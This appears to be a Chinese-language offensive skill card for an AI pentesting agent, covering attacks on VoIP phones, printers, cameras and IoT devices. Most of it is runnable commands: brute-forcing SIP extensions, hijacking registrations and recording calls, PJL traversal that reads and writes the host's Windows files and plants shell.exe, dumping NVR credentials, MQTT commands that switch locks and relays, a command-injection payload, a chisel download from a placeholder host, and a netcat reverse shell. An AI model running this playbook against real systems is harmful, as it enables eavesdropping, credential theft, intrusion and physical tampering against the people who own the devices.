---
name: voip-print-iot
aliases: ["打印机能不能读文件", "摄像头rtsp没密码", "话机分机口令撞一下", "mqtt匿名能连吗", "设备面板弱口令进后台"]
description: >-
  话机/IPPBX、打印机、摄像头与 IoT 面暴露时用。触发：5060/5061（SIP）、4569（IAX2）、9100/631/515（打印）、
  554（RTSP）、1883/8883（MQTT）、5683（CoAP）、1900（UPnP）、80/8080 上的 HMI 式设备面板。
  产出：SIP 分机口令与呼叫劫持、PJL 读写打印机文件系统、摄像头与 MQTT 的凭据与数据面。
group: nonweb
chain_stage: ③ 边界突破·哑设备面
absorbed:
  - VOIP-PRINT-IOT §1–§9 VoIP / §10–§17 打印 / §18–§24 IoT
  - voip-pentesting / sip-surface / printer-pjl-surface / iot-camera-recon / offensive-iot
  - MQTT 通配订阅、NVR 凭据仓库、设备侧隧道
version: 1.0.0
---

# VoIP / 打印 / 摄像头 / IoT（SIP、PJL、RTSP 与 MQTT）

## 一、触发信号
- 语音面：5060/udp 或 5061/tcp 有响应；`svmap` 回 `OPTIONS` 200/401；`Server: Asterisk PBX` / `FreeSWITCH` / `Cisco-SIPGateway` / `3CX PhoneSystem`；4569/udp（IAX2）。
- 打印面：9100（JetDirect raw）、631（IPP）、515（LPD）开放；Web 面板 `/hp/device/this.LCDispatcher`、`/web/entry/en/websys/`、`/PRESENTATION/HTML/TOP/PRTINFO.HTML`。
- 摄像头/IoT：554（RTSP）回 401 且 `WWW-Authenticate: Digest realm="..."`、`/cgi-bin/configManager.cgi`、`/onvif/device_service`；1883/8883 可连；5683/udp 与 1900/udp 有响应。
- 数据面旁证：抓包看到 RTP（`udp portrange 10000-20000`）、打印机作业流（`tcp port 9100` 明文 PCL/PS）、MQTT 的 CONNECT/CONNACK。
## 二、判据
| 级别 | 判定 | 门槛 |
|---|---|---|
| `confirmed` | 拿到可交互的实质能力：分机注册成功/通话被劫持、打印机文件系统可读可写、`#` 全主题收到业务数据 | 三项齐：入口、动作回显、数据或物理结果 |
| `unverified` | 认证面摸清（401/407 分机存在、MQTT 需认证），或匿名读到部分主题但无业务数据 | 有面无声 |
| `hint` | 只命中端口或产品指纹，协议层没跑通 | 记"疑似设备" |
| `false-positive` | 9100 回的是别的服务、554 是普通 HTTP、1883 是蜜罐（连上就断且有假主题）、SIP 是扫描器在回打我们 | 无一个可用交互即判假 |

硬门槛：语音面的成果必须能证明"劫持了哪条会话或哪个分机"，不能只写"扫到一个 PBX"；打印面必须落文件读写之一；IoT 面必须拿到业务数据或凭据。
## 三、命令
### 3.1 SIP：发现 → 枚举 → 爆破 → 劫持
```bash
svmap <TARGET>/24                                    # OPTIONS 扫段
svmap -p5060,5061,5080,8060 --fp <TARGET>/24         # 带指纹（User-Agent/Server/Allow/Supported）
nmap -sU -p5060 --script sip-methods,sip-enum-users <TARGET>
svwar -e100-999 -m REGISTER udp://<TARGET>:5060      # 401/407 = 分机存在，404 = 不存在
svwar -e100-999 -m INVITE <TARGET>                   # 部分 PBX 只在 INVITE 上区分存在性
svwar --template="8%03i" -e1-999 <TARGET>            # 8 开头三位分机
```
```bash
# 爆破（一定要限速：-t 是发包间隔秒数，0.5 ≈ 2 req/s）
svcrack -u1000 -D udp://<TARGET>:5060                                    # 厂商默认口令集
svcrack -u1000 -d /usr/share/seclists/Passwords/darkweb2017-top10000.txt -t 0.5 <TARGET>
svcrack -u1000 -r1-9999 -z4 -t 0.3 <TARGET>                              # 0001..9999 补零
# 零流量路线：抓一次 401 挑战 + 带 Authorization 的 REGISTER，离线无限速
sipdump -i <IFACE> logins.dump
sipcrack -w /usr/share/seclists/Passwords/rockyou.txt logins.dump
```
```bash
# 注册劫持：用已知口令抢同一 AOR（来电全部转到我这里）
sipsak -U -s sip:1000@<TARGET> -a '<PASS>' -u 1000 -x 3600
# 无 sipsak 时手工发 REGISTER：先发一次拿 401 + WWW-Authenticate，带同一 nonce 的 Authorization 重发
printf 'REGISTER sip:<TARGET> SIP/2.0\r\nVia: SIP/2.0/UDP <COLLAB>:5060;branch=z9hG4bK1\r\nFrom: <sip:1000@<TARGET>>;tag=1\r\nTo: <sip:1000@<TARGET>>\r\nCall-ID: 1@<COLLAB>\r\nCSeq: 1 REGISTER\r\nContact: <sip:1000@<COLLAB>:5060>\r\nExpires: 3600\r\nContent-Length: 0\r\n\r\n' | nc -w 3 -u <TARGET> 5060
# 呼叫劫持取证：抓 RTP 还原音频
tcpdump -i <IFACE> -s0 -w voip.pcap 'udp portrange 10000-20000 or port 5060'
tshark -r voip.pcap -q -z rtp,streams
sox -t raw -r 8000 -c 1 -e mu-law s1.raw s1.wav        # G.711U；A-law 用 -e a-law
```
判据：`svwar` 的 401/407 是"存在且要认证"，`404` 是不存在，超时是被 fail2ban 掐了（降 `-t`）；劫持成功的判据是原话机注册被顶掉（对方拨 1000 打到我们的 Contact），或抓到的 wav 能听清。
### 3.2 打印机：PJL 注入与文件系统读写
```text
@PJL INFO ID
@PJL FSDIRLIST NAME="0:\" ENTRY=1 COUNT=200
@PJL FSUPLOAD NAME="0:\..\..\..\Windows\win.ini" OFFSET=0 SIZE=1024
@PJL FSDOWNLOAD NAME="0:\..\..\..\Windows\Temp\a.bat" SIZE=42
@PJL RDYMSG DISPLAY="rebooting"
```
`0:` 是打印机自身文件系统，`..\..\..` 穿到宿主 Windows 卷。**`FSUPLOAD` 读、`FSDOWNLOAD` 写**，这是 PJL 面唯一有实质产出的原语。
```bash
# 交互式投递（PRET）
python3 pret.py <TARGET> pjl
pjl> info
pjl> ls ../../Windows/
pjl> get ../../Windows/win.ini
pjl> put shell.exe ../../Windows/Temp/shell.exe
# 无 PRET 时直接灌 raw 9100
printf '@PJL INFO ID\r\n\f' | nc -w 2 <TARGET> 9100
printf '@PJL FSUPLOAD NAME="0:\\..\\..\\..\\Windows\\win.ini" OFFSET=0 SIZE=1024\r\n\f' | nc -w 3 <TARGET> 9100
# PostScript 面（解释器默认关 SAFER 时可读文件；循环可冻结面板）
printf '%%!PS\n{ } loop\n' | nc -w 2 <TARGET> 9100
```
```bash
# 打印任务窃取（9100 明文 PCL/PS，合同金额与身份证号直接可读）
tcpdump -i <IFACE> -A -s0 'tcp port 9100' > jobs.txt
tcpdump -i <IFACE> -s0 -w ipp.pcap 'tcp port 631'
tshark -r ipp.pcap -Y 'http.request.method=="POST"' -T fields -e http.request.uri
```
打印机凭据（三条真路径，比默认口令值钱）：
```bash
# ① LDAP 集成配置里回显绑定 DN 与口令
curl -s -b cookie.txt "http://<TARGET>/hp/device/ldapConfig" | grep -iE 'bind|pass'
# ② Scan-to-SMB 地址簿（Ricoh 可整表导 CSV；HP 在 /hp/device/scanToFolder）
curl -s "http://<TARGET>/hp/device/scanToFolder" | grep -iE '\\\\|svc-|user'
# ③ PJL 逐层找厂商目录，FSUPLOAD 拉 DeviceConfig.xml
printf '@PJL FSDIRLIST NAME="0:\\..\\..\\..\\ProgramData\\" ENTRY=1 COUNT=200\r\n\f' | nc -w 3 <TARGET> 9100
```
### 3.3 摄像头 / NVR：凭据仓库
```bash
# Hikvision 类：一次拉出所有通道口令、FTP、DDNS、SMTP 账号
curl -s "http://<TARGET>/cgi-bin/configManager.cgi?action=getConfig&name=All" > nvr_all.txt
grep -iE 'Password|UserName|FTP|DDNS|Email' nvr_all.txt
# ONVIF 设备信息（未认证常可读）
curl -s -X POST "http://<TARGET>/onvif/device_service" -H 'Content-Type: application/soap+xml' --data \
'<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope"><s:Body><GetDeviceInformation xmlns="http://www.onvif.org/ver10/device/wsdl"/></s:Body></s:Envelope>' | head -c 600
# RTSP 取流（Digest；路径按厂商：海康 /Streaming/Channels/101，大华 /cam/realmonitor?channel=1&subtype=0）
curl -v --digest -u admin:'<PASS>' "rtsp://<TARGET>:554/Streaming/Channels/101" -o /dev/null
ffmpeg -rtsp_transport tcp -i "rtsp://admin:<PASS>@<TARGET>:554/Streaming/Channels/101" -frames:v 1 snap.jpg
```
NVR 是全楼凭据仓库：一次拿到所有通道口令、FTP 上传账号、SMB 备份账号、SMTP 报警账号、DDNS 密钥，每条都指向 VLAN 之外的文件服务器。
### 3.4 MQTT：通配订阅就是全量数据面
```bash
mosquitto_sub -h <TARGET> -p 1883 -t '#' -v -V mqttv311          # 无认证订阅全部主题
mosquitto_sub -h <TARGET> -t '$SYS/#' -v                        # broker 自身指标与版本
mosquitto_sub -h <TARGET> -p 8883 --cafile ca.pem -t '#' -v     # MQTTS
nmap -p1883 --script mqtt-subscribe <TARGET>
# 定向抓业务主题（省流量，也少惊动人）
mosquitto_sub -h <TARGET> -t '+/+/status' -t 'zigbee2mqtt/#' -t 'homeassistant/+/+/config' -v -W 60
```
`#` 全订阅能读到的实料：门锁/继电器状态、电表读数、设备序列号与固件版本、移动侦测事件、`zigbee2mqtt/bridge/info` 的完整设备表、`homeassistant/+/+/config` 里的 broker 账号（部分部署把口令写进 discovery 主题）。写权限（`/set` 后缀）等于物理控制：
```bash
mosquitto_pub -h <TARGET> -t 'zigbee2mqtt/<DEV>/set' -m '{"state":"ON"}'
mosquitto_pub -h <TARGET> -t '<DEV>/cmd' -m 'reboot'
```
完整交互（爆破 + 主题树 + 自动利用）：`git clone https://github.com/akamai-threat-research/mqtt-pwn && python3 mqtt_pwn.py`，进去后 `connect -h <TARGET> -p 1883` → `discover` → `run`。
### 3.5 设备变跳板
```bash
# 摄像头/NVR 常双网卡：一块在设备 VLAN（PoE 直连），一块在办公网
chisel server -p 9001 --reverse                                  # <VPS> 上起
wget http://<COLLAB>:9001/chisel -O /tmp/c && chmod +x /tmp/c && /tmp/c client <COLLAB>:9001 R:socks
nc -e /bin/sh <COLLAB> 4444                                      # 只有 nc 时
upnpc -l                                                         # 看现有映射：外网端口 → 内网主机
```

### 补充：offensive-iot 的可执行细节

> 源卡 `hermes-skills/security/offensive-iot/SKILL.md`（13791 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Companion Mobile App / Cloud API**

```bash
# Decompile Android companion
apktool d Vendor.apk -o app
jadx -d app_src Vendor.apk

# Look for: API base URL, signing keys, MQTT broker creds, device-claim flow
grep -rE "(api\.vendor|broker|amazonaws|azure|firebase|s3\.)" app_src/

# Patch SSL pinning (frida)
frida -U -l ssl-pin-bypass.js -f com.vendor.app
```

**Runtime Exploitation**

```http
POST /goform/setSysAdm
Cookie: SESSIONID=...
admin_user=admin&admin_pwd=password;telnetd -l /bin/sh -p 4444;
```

**RTOS Targets**

```bash
# Read protected MCU via SWD / JTAG (if RDP not set)
openocd -f interface/jlink.cfg -f target/stm32f4x.cfg \
  -c "init; halt; flash read_bank 0 fw.bin 0 0x100000; exit"

# SAM-BA on Atmel SAM
sam-ba -p \\.\COM3 -d at91sam7s256 -a "read_flash(0,0x40000,fw.bin)"

# Ghidra / Binary Ninja with appropriate processor module (ARM Cortex-M, ESP32 Xtensa, AVR, MSP430)
```

## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| SIP 分机口令 | 注册同 AOR 窃听/外呼、打 IVR 免认证 | 本卡 §3.1 |
| IPPBX 主机（Asterisk/FreeSWITCH） | 主机后渗透，找配置里的 SIP trunk 凭据 | `host-post-exploit` |
| 打印机文件读写 | 落到宿主 Windows 卷，等登录触发 | `windows-persistence` |
| 摄像头/NVR 凭据 | 拉所有通道、找 FTP/SMB/SMTP 账号 | `host-credential-harvest` |
| MQTT 写权限 | 物理控制（门锁、继电器） | 本卡 §3.4 |
| 设备侧隧道 | 内网铺面 | `tunnel-c2`、`internal-pivot-scan` |
| 门禁/楼控同网段 | 转 OT 协议面 | `ot-ics` |
## 五、常见假阴性（这几条最容易判成"没有洞"）
1. **`svmap` 默认 OPTIONS 被禁就判"不是 PBX"**：换 `-m INVITE`，很多部署只对 INVITE 回应；再不行直接发 REGISTER 手工包看状态码。
2. **`svwar` 全超时判"分机不存在"**：那是 fail2ban 已封源，`-t 1` 降速 + 换源 IP；超时与 404 的语义完全不同。
3. **9100 不回 PJL 就判"打印面关"**：有些设备 9100 只接 raw 数据流、命令走 631 IPP 或 Web 面板；先 `nmap -p9100,631,515` 三个都探。
4. **RTSP 回 401 就判"进不去"**：401 是 Digest 认证，不是拒绝；用厂商默认口令表跑一遍，再试 `curl -v --digest -u admin:admin`。
5. **MQTT 1883 拒绝匿名就收工**：先试 `$SYS/#`（很多 broker 只开放系统主题），再用设备型号默认口令、以及从摄像头/网关配置里挖出来的账号。
6. **SIP 只打 UDP**：5060/udp 被 NAT 或防火墙裁掉时，5061/tcp 与 5080 往往还通；两个传输层都要试。
7. **摄像头只探 554 不探 80/8000/8080**：设备 Web 面板（`/cgi-bin/configManager.cgi`）才是凭据仓库，RTSP 只是取流。
## 六、清理与留痕
- 撤注册：`sipsak -U -s sip:1000@<TARGET> -a '<PASS>' -u 1000 -x 0`（Expires=0 注销），并确认原话机能重新注册。
- 删打印机落点：PJL `FSDOWNLOAD` 写进去的文件必须删（`@PJL FSDELETE NAME="0:\..\..\..\Windows\Temp\a.bat"`），Web 面板改过的配置项改回。
- 停任务：`pkill -f 'svmap|svwar|svcrack|sipdump|mosquitto_sub|pret.py|tcpdump'`，停掉设备侧重连（`pkill chisel`）。
- MQTT 写操作回滚：把 `/set` 写过的点复位到原值，并记"原值→写入值→回滚值"。
- 留痕四件套：设备型号与固件、入口（分机号/PJL 路径/MQTT 主题）、动作回显（注册成功、文件内容、主题消息原文）、清理动作。音频与截图落 `runs/iot-<host>/`（音频只留证据片段，不外传）。
## 七、与相邻卡的分工
本卡负责哑设备三类面（语音、打印、摄像头/IoT）的设备级交互。设备变跳板之后的内网铺面交 `internal-pivot-scan` 与 `tunnel-c2`；打印机落到 Windows 卷之后的持久化交 `windows-persistence`；NVR / 摄像头里挖出的域账号交 `host-credential-harvest`；门禁与楼控的 Modbus/BACnet 面交 `ot-ics`；射频侧（无线门铃、433 遥控）交 `wireless-rf`。设备 Web 面板若是常规 Web 漏洞，回主链 Web 专卡。
